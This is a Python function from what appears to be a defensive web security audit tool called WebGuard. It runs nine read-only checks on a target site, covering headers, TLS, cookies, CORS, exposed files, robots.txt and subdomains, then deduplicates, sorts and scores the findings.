def run_audit(target_url, callback=None, progress_callback=None):
    all_findings = []

    def log(msg):
        if callback: callback(msg)

    def prog(pct):
        if progress_callback: progress_callback(pct)

    if not target_url.startswith(("http://", "https://")):
        target_url = "https://" + target_url

    log(f"[*] WebGuard Security Audit")
    log(f"[*] Target:  {target_url}")
    log(f"[*] Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    log(f"[*] Mode:    Defensive / Read-only — no attack payloads")
    log("=" * 60)
    prog(5)

    log("\n[MODULE 1/9] Security Header Audit...")
    hf = audit_security_headers(target_url, callback=log)
    all_findings.extend(hf)
    missing = [f for f in hf if f["title"].startswith("Missing")]
    log(f"[+] {len(missing)} missing headers | {len(hf) - len(missing)} other findings")
    prog(18)

    log("\n[MODULE 2/9] SSL/TLS Certificate Analysis...")
    sf = audit_ssl(target_url, callback=log)
    all_findings.extend(sf)
    prog(30)

    log("\n[MODULE 3/9] HTTP->HTTPS Redirect Check...")
    rf = check_https_redirect(target_url, callback=log)
    all_findings.extend(rf)
    prog(40)

    log("\n[MODULE 4/9] Cookie Security Audit...")
    cf = audit_cookies(target_url, callback=log)
    all_findings.extend(cf)
    log(f"[+] {len(cf)} cookie finding(s)")
    prog(52)

    log("\n[MODULE 5/9] CORS Policy Audit...")
    cors_f = audit_cors(target_url, callback=log)
    all_findings.extend(cors_f)
    prog(62)

    log("\n[MODULE 6/9] Sensitive File Exposure Check...")
    file_f = check_sensitive_files(target_url, callback=log)
    all_findings.extend(file_f)
    prog(72)

    log("\n[MODULE 7/9] robots.txt & sitemap.xml Audit...")
    rb_f = audit_robots_sitemap(target_url, callback=log)
    all_findings.extend(rb_f)
    prog(80)

    log("\n[MODULE 8/9] Technology Fingerprinting...")
    technologies = fingerprint_technologies(target_url, callback=log)
    prog(88)

    log("\n[MODULE 9/9] Subdomain Discovery...")
    sub_f, subdomains = discover_subdomains(target_url, callback=log)
    all_findings.extend(sub_f)
    log(f"[+] {len(subdomains)} subdomain(s) found")
    prog(96)

    # Deduplicate + sort
    seen, unique = set(), []
    for f in all_findings:
        if f["id"] not in seen:
            seen.add(f["id"])
            unique.append(f)
    unique.sort(key=lambda x: SEV_ORDER.get(x["severity"], 9))

    score, grade = calculate_score(unique)
    log(f"\n{'='*60}")
    log(f"[DONE] {len(unique)} findings | Score: {score}/100 (Grade {grade})")
    prog(100)

    return unique, technologies, subdomains, score, grade
